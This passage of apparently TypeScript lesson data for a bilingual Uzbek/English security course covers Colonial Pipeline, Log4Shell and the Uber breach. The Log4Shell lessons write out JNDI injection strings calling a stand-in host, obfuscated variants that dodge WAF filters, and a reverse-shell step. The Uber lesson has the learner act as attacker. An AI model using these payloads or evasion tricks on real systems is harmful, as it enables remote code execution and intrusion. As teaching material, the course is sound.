        "Billing ishlamagani va hujum OT’ga o‘tishidan xavotirlanib, Colonial 8 850 km’lik quvurni 6 kunga to‘xtatdi. Bir necha shtatda favqulodda holat e’lon qilindi, yoqilg‘i shoxobchalarida tanqislik bo‘ldi. Butun hujum MFA’siz bitta eski VPN hisobidan boshlangan. Shundan keyin AQSh quvur operatorlariga majburiy kiberxavfsizlik talablarini kiritdi.",
        "With billing down and fearing the attack might reach OT, Colonial shut its 8,850 km pipeline for six days. Several states declared emergencies and fuel ran short at stations. The whole attack began with one old VPN account without MFA. Afterwards the US introduced mandatory cybersecurity rules for pipeline operators.",
      ),
    },
  },
  {
    id: 13,
    group: COLONIAL,
    title: t(
      "Colonial Pipeline: zanjirni uzing",
      "Colonial Pipeline: cut the chain",
    ),
    minutes: 8,
    intro: t(
      "Endi siz kompaniyaning xavfsizlik rahbarisiz. Hujum zanjirining har bir bo‘g‘ini uchun uni uzib qo‘yishi mumkin bo‘lgan bitta nazorat chorasini tanlang.",
      "Now you lead the company’s security. For every link of the attack chain, choose the one control that would have cut it.",
    ),
    analogy: t(
      "Shveytsariya pishlog‘i modeli: har bir himoya qatlamida teshiklar bor. Hujum faqat barcha teshiklar bir chiziqqa tushganda o‘tadi — bitta qatlamni yopish kifoya.",
      "The Swiss cheese model: every layer of defence has holes. An attack only gets through when all the holes line up — closing one layer is enough.",
    ),
    theory: [
      t(
        "Chuqur himoya (defence in depth) — bitta qulfga emas, bir-birini to‘ldiruvchi bir necha qatlamga tayanish: hisoblar boshqaruvi, MFA, monitoring, segmentatsiya va zaxira.",
        "Defence in depth means relying on several layers that back each other up — account management, MFA, monitoring, segmentation and backups — not on one lock.",
      ),
      t(
        "Har bir chora qaysi bo‘g‘inga ta’sir qilishini tushunish muhim: masalan, zaxira nusxa kirishni to‘xtatmaydi, lekin zararni kamaytiradi; MFA esa zararni emas, kirishni to‘xtatadi.",
        "It matters which link each control acts on: backups don’t stop the break-in but reduce the damage; MFA doesn’t reduce damage, it stops the break-in.",
      ),
    ],
    task: t(
      "Zanjirning 6 bo‘g‘inining har biri uchun uni uzadigan chorani tanlang.",
      "For each of the chain’s 6 links, pick the control that cuts it.",
    ),
    hint: t(
      "Har bir bo‘g‘inda o‘zingizdan so‘rang: shu chora bo‘lganida hujumchi aynan shu qadamni bajara olarmidi?",
      "For each link ask: with this control in place, could the attacker still take exactly this step?",
    ),
    widget: {
      type: "breaker",
      links: [
        {
          step: t(
            "Xodim paroli boshqa saytdan sizib chiqqan va qayta ishlatilgan",
            "An employee’s password leaked from another site and was reused",
          ),
          options: [
            t("Antivirusni yangilash", "Update the antivirus"),
            t(
              "Parollarni sizib chiqqan bazalarga solishtirib, mos kelganini majburan almashtirish",
              "Check passwords against breach lists and force a change on a match",
            ),
            t("Disklarni shifrlash", "Encrypt the disks"),
          ],
          answer: 1,
          why: t(
            "Have I Been Pwned kabi bazalar bilan tekshiruv qayta ishlatilgan parolni hujumchidan oldin topadi.",
            "Checking against lists like Have I Been Pwned finds the reused password before the attacker does.",
          ),
        },
        {
          step: t(
            "Ishlatilmayotgan eski VPN hisobi hali faol",
            "An unused old VPN account is still active",
          ),
          options: [
            t("VPN tezligini oshirish", "Make the VPN faster"),
            t(
              "Firewall loglarini uzoqroq saqlash",
              "Keep firewall logs longer",
            ),
            t(
              "Ishlatilmayotgan hisoblarni muntazam topib o‘chirish",
              "Regularly find and disable unused accounts",
            ),
          ],
          answer: 2,
          why: t(
            "Hisob bo‘lmasa — parolning sizib chiqishi ham ahamiyatsiz.",
            "No account, no use for the leaked password.",
          ),
        },
        {
          step: t(
            "VPN faqat parol bilan kirishga ruxsat beradi",
            "The VPN lets you in with a password alone",
          ),
          options: [
            t(
              "MFA’ni majburiy qilish (ilova yoki FIDO2 kalit)",
              "Make MFA mandatory (an app or a FIDO2 key)",
            ),
            t(
              "Parolni 16 belgiga uzaytirish",
              "Make the password 16 characters",
            ),
            t("VPN portini o‘zgartirish", "Change the VPN port"),
          ],
          answer: 0,
          why: t(
            "Parol o‘g‘irlangan bo‘lsa ham, ikkinchi omilsiz kirib bo‘lmaydi. Uzun parol esa sizib chiqqanda baribir yordam bermaydi.",
            "Even with the password stolen, there’s no way in without the second factor. A long password doesn’t help once it has leaked.",
          ),
        },
        {
          step: t(
            "2 soat ichida ~100 GB tashqariga chiqib ketdi",
            "About 100 GB left the network in two hours",
          ),
          options: [
            t(
              "Parollarni har oyda o‘zgartirish",
              "Change passwords every month",
            ),
            t(
              "Chiquvchi trafikni kuzatib, g‘ayrioddiy katta yuklashlarga ogohlantirish",
              "Watch outbound traffic and alert on unusually large uploads",
            ),
            t("Ekran saqlovchisini o‘chirish", "Turn off screensavers"),
          ],
          answer: 1,
          why: t(
            "Odatdagidan yuzlab marta katta chiquvchi oqim — aniq signal. Uni o‘z vaqtida ko‘rish shifrlashdan oldin hujumni to‘xtatishga imkon beradi.",
            "Outbound traffic hundreds of times above normal is a clear signal. Seeing it in time can stop the attack before encryption.",
          ),
        },
        {
          step: t(
            "IT shifrlangach, OT’ga o‘tish xavfi sabab quvur to‘xtatildi",
            "After IT was encrypted, the pipeline was shut for fear of spread to OT",
          ),
          options: [
            t("Hamma tarmoqni bitta qilish", "Merge all networks into one"),
            t(
              "OT kompyuterlariga messenjer o‘rnatish",
              "Install messengers on OT computers",
            ),
            t(
              "IT va OT tarmoqlarini qat’iy ajratish va OT’ni IT’siz boshqarish rejasi",
              "Strictly separate IT and OT and plan to run OT without IT",
            ),
          ],
          answer: 2,
          why: t(
            "Ajratilgan va mustaqil ishlay oladigan OT bo‘lsa, ofis tarmog‘idagi hujum quvurni to‘xtatishga majbur qilmaydi.",
            "With a separated OT that can run on its own, an attack on the office network doesn’t force the pipeline to stop.",
          ),
        },
        {
          step: t(
            "Dekriptor sekin — tizimlarni tiklash kunlar oldi",
            "The decryptor was slow — recovery took days",
          ),
          options: [
            t(
              "Oflayn, o‘zgartirib bo‘lmaydigan zaxira nusxalar va muntazam tiklash mashqlari",
              "Offline, immutable backups and regular restore drills",
            ),
            t("To‘lovni tezroq to‘lash", "Pay the ransom faster"),
            t("Fayllarni ZIP qilib saqlash", "Store files as ZIPs"),
          ],
          answer: 0,
          why: t(
            "Tekshirilgan zaxiradan tiklash to‘lovsiz va tezroq bo‘ladi. Mashq qilinmagan zaxira esa kerakli kuni ishlamay qolishi mumkin.",
            "Restoring from tested backups is faster and needs no ransom. Backups never rehearsed may fail on the day you need them.",
          ),
        },
      ],
    },
  },

  // --- Log4Shell ---------------------------------------------------------------
  {
    id: 14,
    group: LOG4SHELL,
    title: t(
      "Log4Shell: satr qanday kodga aylanadi",
      "Log4Shell: how a string becomes code",
    ),
    minutes: 9,
    intro: t(
      "2021-yil 9-dekabrda Java dunyosining eng mashhur log kutubxonasi Log4j’da CVSS bo‘yicha 10/10 ball olgan zaiflik oshkor bo‘ldi. Serverni egallash uchun uning jurnaliga bitta maxsus satr yozdirish kifoya edi — masalan, Minecraft chatida yoki brauzerning User-Agent sarlavhasida.",
      "On 9 December 2021 a flaw scored 10 out of 10 on CVSS was disclosed in Log4j, the most popular logging library in the Java world. Taking over a server only needed one special string to reach its log — in a Minecraft chat message or a browser’s User-Agent header, for example.",
    ),
    analogy: t(
      "Kotib tashrif buyuruvchilar daftariga ismlarni yozadi. Kimdir ismi o‘rniga “bu yozuvni o‘qigach, 5-xonadagi seyfni ochib, ichidagini menga yubor” deb yozadi — va kotib buni bajaradi.",
      "A receptionist writes visitors’ names in a book. Someone writes, instead of a name, “after reading this, open the safe in room 5 and send me its contents” — and the receptionist does it.",
    ),
    theory: [
      t(
        "Log4j satr ichidagi ${…} ko‘rinishidagi “qidiruv”larni (lookup) avtomatik bajaradi. ${jndi:ldap://…} esa JNDI orqali tashqi LDAP serveriga murojaat qilib, u ko‘rsatgan Java klassini yuklashi mumkin edi.",
        "Log4j automatically evaluated “lookups” written as ${…} inside a string. ${jndi:ldap://…} made it contact an outside LDAP server over JNDI and could load the Java class it pointed to.",
      ),
      t(
        "Zaif versiyalar: Log4j 2.0-beta9 dan 2.14.1 gacha. Tuzatishlar: 2.15.0, so‘ng 2.16.0 (JNDI sukut bo‘yicha o‘chirildi), keyin 2.17.0 va 2.17.1 — qo‘shimcha topilgan xatolar uchun.",
        "Vulnerable versions: Log4j 2.0-beta9 to 2.14.1. Fixes: 2.15.0, then 2.16.0 (JNDI off by default), then 2.17.0 and 2.17.1 for further bugs.",
      ),
      t(
        "Muammo kutubxona minglab mahsulot ichida “yashiringanida” edi: ko‘p kompaniyalar o‘zida Log4j borligini ham bilmagan. Shundan keyin SBOM — dastur tarkibidagi barcha kutubxonalar ro‘yxati — keng talab qilina boshlandi.",
        "The real problem was the library hiding inside thousands of products: many companies didn’t even know they had Log4j. Since then SBOMs — lists of every library inside a product — have become a common requirement.",
      ),
    ],
    task: t(
      "Log4Shell hujumini boshidan oxirigacha ijro eting va har bir xabarda nima bo‘layotganini kuzating.",
      "Play the Log4Shell attack from start to finish and watch what happens at every message.",
    ),
    hint: t(
      "“Ijro” tugmasini bosing yoki “Keyingi qadam” bilan bittalab o‘ting. Hujum server o‘zi hujumchiga ulanganda tugaydi.",
      "Press Play or step through with Next step. The attack ends when the server connects back to the attacker itself.",
    ),
    widget: {
      type: "sequence",
      actors: [
        { id: "attacker", label: t("Hujumchi", "Attacker"), icon: "terminal" },
        {
          id: "server",
          label: t("Veb-server (Log4j 2.14)", "Web server (Log4j 2.14)"),
          icon: "server",
        },
        {
          id: "ldap",
          label: t("Hujumchining LDAP serveri", "Attacker’s LDAP server"),
          icon: "globe",
        },
        {
          id: "http",
          label: t("Hujumchining HTTP serveri", "Attacker’s HTTP server"),
          icon: "globe",
        },
      ],
      steps: [
        {
          from: "attacker",
          to: "server",
          label: "User-Agent: ${jndi:ldap://evil.example/a}",
          detail: t(
            "Oddiy so‘rov — faqat User-Agent sarlavhasiga maxsus satr qo‘yilgan. Login ham, zaif sahifa ham kerak emas.",
            "An ordinary request — only the User-Agent header carries a special string. No login and no special page needed.",
          ),
          tone: "error",
        },
        {
          from: "server",
          to: "ldap",
          label: "LDAP lookup: a",
          detail: t(
            'Server so‘rovni jurnalga yozadi: log.info("UA: " + ua). Log4j satrdagi ${jndi:…} ni ko‘rib, hujumchining LDAP serveriga murojaat qiladi.',
            'The server logs the request: log.info("UA: " + ua). Log4j sees ${jndi:…} in the string and calls the attacker’s LDAP server.',
          ),
        },
        {
          from: "ldap",
          to: "server",
          label: "Reference → http://evil.example/Exploit.class",
          detail: t(
            "LDAP javobi: “siz so‘ragan obyekt mana bu manzildagi Java klassida”.",
            "The LDAP reply: “the object you asked for is a Java class at this address”.",
          ),
        },
        {
          from: "server",
          to: "http",
          label: "GET /Exploit.class",
          detail: t(
            "Server klassni hujumchining HTTP serveridan yuklab oladi.",
            "The server downloads the class from the attacker’s HTTP server.",
          ),
        },
        {
          from: "http",
          to: "server",
          label: "Exploit.class",
          detail: t(
            "Klass yuklanishi bilan uning kodi serverda bajariladi — masofadan kod bajarish (RCE).",
            "As soon as the class loads, its code runs on the server — remote code execution (RCE).",
          ),
          tone: "error",
        },
        {
          from: "server",
          to: "attacker",
          label: "reverse shell",
          detail: t(
            "Server o‘zi hujumchiga ulanib, unga buyruq qatorini ochib beradi. Tashqi ulanishlarni (egress) cheklash shu qadamni va LDAP so‘rovini to‘sib qo‘ygan bo‘lardi.",
            "The server connects back and hands the attacker a shell. Restricting outbound connections (egress) would have blocked this step and the LDAP call.",
          ),
          tone: "error",
        },
      ],
    },
  },
  {
    id: 15,
    group: LOG4SHELL,
    title: t(
      "Log4Shell: niqoblangan hujumlarni ovlash",
      "Log4Shell: hunting disguised attacks",
    ),
    minutes: 8,
    intro: t(
      "Zaiflik oshkor bo‘lgan kunning o‘zidayoq butun internet skanerlana boshladi. WAF’lar “${jndi:” matnini to‘sishga o‘tdi — hujumchilar esa satrni niqoblashni boshladi.",
      "On the day of disclosure the whole internet started being scanned. WAFs began blocking the text “${jndi:” — and attackers began disguising it.",
    ),
    analogy: t(
      "Qo‘riqchiga “qizil kurtkali odamni kiritma” deyilgan bo‘lsa, o‘g‘ri ko‘k kurtka kiyib keladi. Belgiga emas, xatti-harakatga qarash kerak.",
      "If the guard is told “don’t let in the man in the red jacket”, the thief comes in blue. Watch the behaviour, not the costume.",
    ),
    theory: [
      t(
        "Niqoblash usullari: ${${lower:j}ndi:…} (harfni boshqa qidiruv bilan hosil qilish), ${${::-j}${::-n}${::-d}${::-i}:…} (standart qiymat sintaksisi), URL kodlash ($%7Bjndi:…%7D) va boshqa protokollar (ldap, rmi, dns).",
        "Disguises: ${${lower:j}ndi:…} (making a letter with another lookup), ${${::-j}${::-n}${::-d}${::-i}:…} (default-value syntax), URL encoding ($%7Bjndi:…%7D) and other protocols (ldap, rmi, dns).",
      ),
      t(
        "${jndi:dns://…} odatda skaner: u kod yuklamaydi, faqat server zaifligini tekshiradi — DNS so‘rov kelsa, server zaif. Lekin bu ham hujumning birinchi qadami.",
        "${jndi:dns://…} is usually a scanner: it loads no code, only checks whether the server is vulnerable — if a DNS query arrives, it is. Still, it is the first step of an attack.",
      ),
      t(
        "Satrda “${” borligining o‘zi hujum emas: oddiy foydalanuvchi ham shunday matn yozishi mumkin. Hujumning belgisi — “jndi” qidiruvi, qanday niqoblangan bo‘lmasin.",
        "A “${” alone is not an attack: an ordinary user may type such text. The sign of the attack is a “jndi” lookup, however it is disguised.",
      ),
    ],
    task: t(
      "Jurnaldan barcha Log4Shell urinishlarini — jumladan niqoblanganlarini ham — belgilang.",
      "Flag every Log4Shell attempt in the log — the disguised ones too.",
    ),
    hint: t(
      "Har bir qatorda j-n-d-i harflari ketma-ket “yig‘ilishini” qidiring: ochiq, bo‘lingan yoki %7B/%7D bilan kodlangan. Oddiy matndagi ${…} — tuzoq.",
      "In each line look for the letters j-n-d-i being “assembled”: plain, split up or with %7B/%7D encoding. A ${…} in ordinary text is a trap.",
    ),
    widget: {
      type: "loghunt",
      source: "shop-api · access.log",
      lines: [
        '198.51.100.12 "GET /products?id=42" 200 ua="Mozilla/5.0 (Windows NT 10.0)"',
        '203.0.113.77 "GET /" 200 ua="${jndi:ldap://203.0.113.77:1389/a}"',
        '198.51.100.31 "POST /login" 302 ua="Mozilla/5.0 (iPhone)"',
        '192.0.2.140 "GET /search?q=${${lower:j}ndi:${lower:r}mi://192.0.2.140/x}" 200 ua="curl/7.68"',
        '198.51.100.12 "GET /cart" 200 ua="Mozilla/5.0 (Windows NT 10.0)"',
        '203.0.113.5 "GET /" 200 x-api-version="${${::-j}${::-n}${::-d}${::-i}:ldap://203.0.113.5/o}"',
        '198.51.100.44 "GET /search?q=${price}+so‘m" 200 ua="Mozilla/5.0 (Linux; Android)"',
        '192.0.2.9 "GET /" 200 ua="${jndi:dns://192.0.2.9/probe}"',
        '198.51.100.31 "GET /account" 200 ua="Mozilla/5.0 (iPhone)"',
        '203.0.113.200 "GET /?s=$%7Bjndi:ldap://203.0.113.200/z%7D" 200 ua="Go-http-client/1.1"',
      ],
      bad: [1, 3, 5, 7, 9],
      why: t(
        "Beshta urinish: ochiq ${jndi:ldap}, ${lower:j} bilan yig‘ilgan rmi, ${::-j}… bilan bo‘lingan ldap, DNS orqali tekshiruvchi skaner va URL kodlangan variant. Qidiruvdagi ${price} esa oddiy matn — unda jndi yo‘q. Faqat “${jndi:” ni qidiradigan filtr beshtadan uchtasini o‘tkazib yuboradi — shuning uchun asosiy himoya filtr emas, Log4j’ni 2.17.1+ ga yangilash va tashqi ulanishlarni cheklash.",
        "Five attempts: a plain ${jndi:ldap}, an rmi assembled with ${lower:j}, an ldap split with ${::-j}…, a DNS scanner probe and a URL-encoded one. The ${price} in the search is plain text — there is no jndi in it. A filter that only looks for “${jndi:” misses three of the five — which is why the real defence is upgrading Log4j to 2.17.1+ and restricting outbound connections, not filtering.",
      ),
    },
  },

  // --- Uber --------------------------------------------------------------------
  {
    id: 16,
    group: UBER,
    title: t("Uber: “ha” tugmasi", "Uber: the “approve” button"),
    minutes: 9,
    intro: t(
      "2022-yil sentyabrda Uber xodimlari ichki Slack’da “Men xakerman, Uber buzildi” degan xabarni ko‘rdi. Hujumchi MFA’ni buzmagan — u xodimni o‘zi “ha” deb bosishga ko‘ndirgan.",
      "In September 2022 Uber staff saw a Slack message: “I announce I am a hacker and Uber has suffered a data breach.” The attacker didn’t break MFA — he talked an employee into pressing “approve”.",
    ),
    analogy: t(
      "Tunda eshik qo‘ng‘irog‘i uzluksiz chalinadi. Bir soatdan keyin kimdir “men qo‘shnimman, eshikni oching, shovqin to‘xtaydi” deydi — charchagan odam ochadi.",
      "The doorbell rings non-stop all night. After an hour someone says “it’s your neighbour, open up and the noise will stop” — a tired person opens.",
    ),
    theory: [
      t(
        "MFA charchog‘i (push bombing): hujumchi to‘g‘ri parol bilan qayta-qayta kirishga urinadi, qurbonning telefoniga o‘nlab tasdiqlash so‘rovi keladi. Oxiri odam charchab yoki adashib “ha” ni bosadi.",
        "MFA fatigue (push bombing): with the right password the attacker keeps trying to log in and the victim’s phone gets dozens of approval prompts. Eventually the person, tired or confused, taps “approve”.",
      ),
      t(
        "PAM (imtiyozli kirishni boshqarish) — administratorlar parollari va kalitlari saqlanadigan seyf. Uning administratori deyarli hamma narsaga kalit oladi.",
        "PAM (privileged access management) is the vault for administrators’ passwords and keys. Its own administrator holds the keys to nearly everything.",
      ),
      t(
        "Skript yoki kod ichida ochiq yozilgan parol — “hardcoded secret”. Papkaga kira oladigan har kim uni o‘qiydi.",
        "A password written inside a script or code is a “hardcoded secret”. Anyone who can open the folder can read it.",
      ),
    ],
    task: t(
      "Hujumchi o‘rnida sotib olingan paroldan Uber’ning butun bulutigacha yetib boring.",
      "As the attacker, get from a bought password to Uber’s entire cloud.",
    ),
    hint: t(
      "Bu hujumda texnik zaiflik deyarli yo‘q: parol sotib olingan, MFA odam orqali o‘tilgan, admin paroli esa skriptda ochiq turgan.",
      "There is barely a technical flaw here: the password was bought, MFA was passed through a person, and the admin password sat in a script.",
    ),
    widget: {
      type: "chain",
      nodes: [
        { id: "attacker", label: ATTACKER, kind: "attacker", x: 9, y: 50 },
        {
          id: "creds",
          label: t(
            "Pudratchining paroli (sotuvda)",
            "Contractor’s password (for sale)",
          ),
          kind: "key",
          x: 28,
          y: 18,
        },
        {
          id: "phone",
          label: t(
            "Pudratchining telefoni (MFA push)",
            "Contractor’s phone (MFA push)",
          ),
          kind: "phone",
          x: 28,
          y: 82,
        },
        {
          id: "vpn",
          label: t("Uber VPN va intraneti", "Uber VPN and intranet"),
          kind: "server",
          x: 50,
          y: 50,
        },
        {
          id: "share",
          label: t(
            "Tarmoq papkasi: PowerShell skript",
            "Network share: PowerShell script",
          ),
          kind: "laptop",
          x: 70,
          y: 18,
        },
        {
          id: "pam",
          label: t("PAM seyfi (admin)", "PAM vault (admin)"),
          kind: "key",
          x: 70,
          y: 82,
        },
        {
          id: "cloud",
          label: t(
            "AWS, GCP, Google Workspace, Slack",
            "AWS, GCP, Google Workspace, Slack",
          ),
          kind: "cloud",
          x: 90,
          y: 50,
        },
      ],
      start: ["attacker"],
      stages: [
        {
          tactic: TACTIC.creds,
          situation: t(
            "Uber pudratchisining shaxsiy qurilmasi avval zararli dastur bilan yuqtirilgan. Uning Uber login va paroli qorong‘i internetda sotuvda.",
            "A Uber contractor’s personal device was infected earlier. Their Uber username and password are for sale on the dark web.",
          ),
          moves: [
            ok(
              t("Shu login va parolni sotib olish", "Buy those credentials"),
              t(
                "Uber’ning bayonotiga ko‘ra, hujumchi pudratchining parolini qorong‘i internetdan sotib olgan bo‘lishi mumkin.",
                "Per Uber’s statement, the attacker likely bought the contractor’s password on the dark web.",
              ),
            ),
            no(
              t(
                "Uber serverlarini zaiflik uchun skanerlash",
                "Scan Uber’s servers for flaws",
              ),
              t(
                "Tayyor parol bor ekan, uzoq va shovqinli yo‘l kerak emas.",
                "With a ready password, the long noisy road is pointless.",
              ),
            ),
            no(
              t("Uber ofisiga ishga kirish", "Get a job at Uber"),
              t(
                "Juda uzoq va xavfli; parol esa sotuvda turibdi.",
                "Far too slow and risky when the password is on sale.",
              ),
            ),
          ],
          hit: ["creds"],
          path: ["attacker", "creds"],
          log: "market: buy uber contractor creds → user@… : ********",
        },
        {
          tactic: TACTIC.access,
          situation: t(
            "Parol to‘g‘ri, lekin har kirishda pudratchining telefoniga MFA tasdiqlash so‘rovi (push) boradi.",
            "The password works, but every login sends an MFA approval prompt (push) to the contractor’s phone.",
          ),
          moves: [
            no(
              t("SIM kartani almashtirish (SIM swap)", "Do a SIM swap"),
              t(
                "Push tasdiq ilovada keladi, SMS’da emas — SIM almashtirish yordam bermaydi.",
                "The push arrives in an app, not by SMS — a SIM swap wouldn’t help.",
              ),
            ),
            ok(
              t(
                "Qayta-qayta kirib, o‘nlab push yuborish, so‘ng WhatsApp’da “Uber IT xizmati” bo‘lib tasdiqlashni so‘rash",
                "Log in again and again to send dozens of pushes, then message on WhatsApp as “Uber IT” asking to approve",
              ),
              t(
                "Bu MFA charchog‘i va ijtimoiy muhandislik birikmasi. Bir soatdan ortiq so‘rovlardan keyin pudratchi tasdiqladi.",
                "MFA fatigue plus social engineering. After more than an hour of prompts the contractor approved.",
              ),
            ),
            no(
              t("MFA kodini taxmin qilish", "Guess the MFA code"),
              t(
                "Push so‘rovni taxmin qilib bo‘lmaydi — uni faqat telefon egasi tasdiqlaydi.",
                "A push can’t be guessed — only the phone’s owner can approve it.",
              ),
            ),
          ],
          hit: ["phone"],
          path: ["creds", "phone"],
          log: "login ×N → push ×N … whatsapp: 'Hi, Uber IT here, please accept' → APPROVED",
        },
        {
          tactic: TACTIC.access,
          situation: t("Kirish tasdiqlandi.", "The login is approved."),
          moves: [
            no(
              t(
                "Darhol Slack’da e’lon qilish",
                "Announce it on Slack right away",
              ),
              t(
                "Hali hech narsa qo‘lga kiritilmagan — avval chuqurroq kirish kerak.",
                "Nothing is taken yet — first get deeper.",
              ),
            ),
            ok(
              t(
                "VPN orqali intranetga ulanib, ichki tarmoqni ko‘zdan kechirish",
                "Connect to the intranet over the VPN and look around",
              ),
              t(
                "Hujumchi pudratchi nomidan ichki tarmoqqa kirdi va ochiq tarmoq papkalarini topdi.",
                "Posing as the contractor, he got onto the internal network and found open network shares.",
              ),
            ),
            no(
              t(
                "Pudratchining parolini almashtirib, uni bloklash",
                "Change the contractor’s password to lock them out",
              ),
              t(
                "Bu pudratchini IT’ga murojaat qilishga undab, hujumni ochib qo‘yardi.",
                "That would send the contractor to IT and expose the attack.",
              ),
            ),
          ],
          hit: ["vpn"],
          path: ["phone", "vpn"],
          log: "vpn connect → intranet: list \\\\shares",
        },
        {
          tactic: TACTIC.creds,
          situation: t(
            "Ichki tarmoqda ko‘p papka hamma uchun ochiq.",
            "Many folders on the internal network are open to everyone.",
          ),
          moves: [
            ok(
              t(
                "Papkalarni titkilab, ichida admin paroli ochiq yozilgan PowerShell skriptini topish",
                "Dig through the shares and find a PowerShell script with an admin password in it",
              ),
              t(
                "Skriptda Uber’ning PAM tizimi (Thycotic) administratori uchun parol ochiq yozilgan edi.",
                "The script contained the password of an administrator of Uber’s PAM system (Thycotic) in plain text.",
              ),
            ),
            no(
              t(
                "Xodimlar kompyuterlariga keylogger o‘rnatish",
                "Install keyloggers on staff computers",
              ),
              t(
                "Sekin va shovqinli; tayyor sir papkada yotgan edi.",
                "Slow and noisy; the secret was lying in a folder.",
              ),
            ),
            no(
              t(
                "VPN serverida zaiflik qidirish",
                "Hunt for flaws on the VPN server",
              ),
              t(
                "Kirish allaqachon bor — keyingi qadam huquqni oshirish.",
                "He’s already in — the next step is more privilege.",
              ),
            ),
          ],
          hit: ["share"],
          path: ["vpn", "share"],
          log: "findstr /si password \\\\share\\scripts\\*.ps1 → pam_admin : ********",
        },
        {
          tactic: TACTIC.privesc,
          situation: t(
            "PAM administratori paroli qo‘lda.",
            "The PAM administrator’s password is in hand.",
          ),
          moves: [
            no(
              t("PAM seyfini o‘chirib tashlash", "Delete the PAM vault"),
              t(
                "Seyfning qiymati — ichidagi kalitlarda.",
                "The vault’s value is the keys inside it.",
              ),
            ),
            ok(
              t(
                "PAM’ga kirib, AWS, GCP, Google Workspace, Slack va boshqa tizimlar sirlarini olish",
                "Log in to PAM and take the secrets for AWS, GCP, Google Workspace, Slack and more",
              ),
              t(
                "PAM — barcha kalitlar seyfi; uning admini amalda hamma narsaning egasi bo‘ldi.",
                "PAM held every key; its admin effectively owned everything.",
              ),
            ),
            no(
              t(
                "Faqat o‘z hisobining parolini o‘zgartirish",
                "Only change his own account’s password",
              ),
              t("Bu huquqni oshirmaydi.", "That gains no privilege."),
            ),
          ],
          hit: ["pam", "cloud"],
          path: ["share", "pam"],
          log: "pam login pam_admin → export secrets: aws, gcp, gsuite, slack …",
        },
      ],
      impact: t(
        "Hujumchi Slack’da o‘zini e’lon qildi — xodimlar avval buni hazil deb o‘ylagan. U HackerOne’dagi zaiflik hisobotlari va ichki vositalarni ham ko‘rgan. Uber bir necha ichki xizmatni vaqtincha o‘chirdi; kompaniyaga ko‘ra mijozlarning karta va sayohat ma’lumotlari olinmagan. Uber hujumni Lapsus$ guruhiga bog‘ladi. Asosiy saboqlar: bitta “ha” bosish yetadigan push MFA va skriptdagi ochiq parol.",
        "The attacker announced himself on Slack — staff first thought it was a joke. He had also seen bug reports on HackerOne and internal tools. Uber temporarily shut several internal services; the company said customers’ card and trip data were not accessed. Uber linked the attack to the Lapsus$ group. Key lessons: push MFA that one tap defeats, and a plain-text password in a script.",
      ),
    },
  },
  {
    id: 17,
    group: UBER,
    title: t("Uber: zanjirni uzing", "Uber: cut the chain"),
    minutes: 7,
    intro: t(
      "Uber hujumining har bir bo‘g‘ini odamlar va jarayonlar bilan bog‘liq. Endi siz xavfsizlik rahbarisiz: har bir bo‘g‘inni uzadigan chorani tanlang.",
      "Every link of the Uber attack is about people and process. Now you lead security: pick the control that cuts each link.",
    ),
    analogy: t(
      "Qulfni kuchaytirish yetmaydi, agar kalit eshik oldidagi gilam ostida yotsa va xodim notanish odamga eshikni ochib bersa.",
      "A stronger lock doesn’t help when the key lies under the mat and staff open the door for strangers.",
    ),
    theory: [
      t(
        "Fishingga chidamli MFA: FIDO2/passkey kalitlari saytning domeniga bog‘langan — ularni boshqa kishi uchun “tasdiqlab” bo‘lmaydi. Raqamni moslashtirish (number matching) esa ko‘r-ko‘rona “ha” bosishni to‘xtatadi.",
        "Phishing-resistant MFA: FIDO2 keys and passkeys are bound to the site’s domain — you can’t “approve” them for someone else. Number matching stops blind approvals.",
      ),
      t(
        "Sirlarni boshqarish: parollar kodda emas, seyfda turadi va skript ularni ishlash paytida vaqtincha oladi. Secret scanning vositalari ochiq qolgan sirlarni avtomatik topadi.",
        "Secrets management: passwords live in a vault, not in code, and scripts fetch them briefly at run time. Secret scanners find exposed secrets automatically.",
      ),
    ],
    task: t(
      "5 ta bo‘g‘inning har biri uchun uni uzadigan chorani tanlang.",
      "For each of the 5 links, pick the control that cuts it.",
    ),
    hint: t(
      "To‘g‘ri chora hujumchining aynan shu qadamini imkonsiz qiladi — shunchaki “yaxshi amaliyot” bo‘lishi yetmaydi.",
      "The right control makes exactly that step impossible — being “good practice” in general isn’t enough.",
    ),
    widget: {
      type: "breaker",
      links: [
        {
          step: t(
            "Pudratchi qurilmasi zararlangan, paroli o‘g‘irlanib sotilgan",
            "The contractor’s device was infected and their password stolen and sold",
          ),
          options: [
            t("Parolni har kuni o‘zgartirish", "Change the password daily"),
            t("Ofisga kamera o‘rnatish", "Install office cameras"),
            t(
              "Faqat boshqariladigan, EDR o‘rnatilgan qurilmalardan kirishga ruxsat berish va sizib chiqqan parollarni kuzatish",
              "Allow access only from managed devices with EDR, and monitor for leaked credentials",
            ),
          ],
          answer: 2,
          why: t(
            "Shaxsiy, nazoratsiz qurilma — o‘g‘irlik manbai. Boshqariladigan qurilma va sizib chiqish monitoringi parolni sotuvga chiqmasdan oldin topadi.",
            "An unmanaged personal device was the source of the theft. Managed devices and leak monitoring catch the password before it’s sold.",
          ),
        },
        {
          step: t(
            "Push MFA — bitta “ha” bosish yetadi",
            "Push MFA — one tap is enough",
          ),
          options: [
            t(
              "FIDO2/passkey yoki raqamni moslashtirishga o‘tish va push so‘rovlar sonini cheklash",
              "Move to FIDO2/passkeys or number matching and limit push prompts",
            ),
            t("Push xabarlarni ovozsiz qilish", "Mute push notifications"),
            t("MFA’ni o‘chirish", "Turn MFA off"),
          ],
          answer: 0,
          why: t(
            "FIDO2 kaliti domenga bog‘langan — uni WhatsApp’dagi “IT xodim” uchun tasdiqlab bo‘lmaydi. Number matching esa ekrandagi raqamni bilmagan odamning “ha” sini ishlatmaydi.",
            "A FIDO2 key is bound to the domain — it can’t be approved for an “IT person” on WhatsApp. Number matching ignores an approval from someone who can’t see the code on screen.",
          ),
        },
        {
          step: t(
            "Xodim WhatsApp’dagi “IT xizmati”ga ishondi",
            "The employee trusted “IT support” on WhatsApp",
          ),
          options: [
            t("WhatsApp’ni butunlay bloklash", "Block WhatsApp entirely"),
            t(
              "O‘qitish: haqiqiy IT hech qachon MFA so‘rovini tasdiqlashni so‘ramaydi; shubhali holatni xabar qilish kanali",
              "Training: real IT never asks you to approve a prompt; a clear channel to report suspicious contact",
            ),
            t("Xodimlarga ko‘proq push yuborish", "Send staff more pushes"),
          ],
          answer: 1,
          why: t(
            "Hujumchi boshqa messenjer yoki qo‘ng‘iroqdan foydalanadi. Qoidani bilgan va xabar qilishni biladigan xodim esa har qanday kanalda to‘xtaydi.",
            "An attacker just switches to another app or a call. An employee who knows the rule and how to report stops on any channel.",
          ),
        },
        {
          step: t(
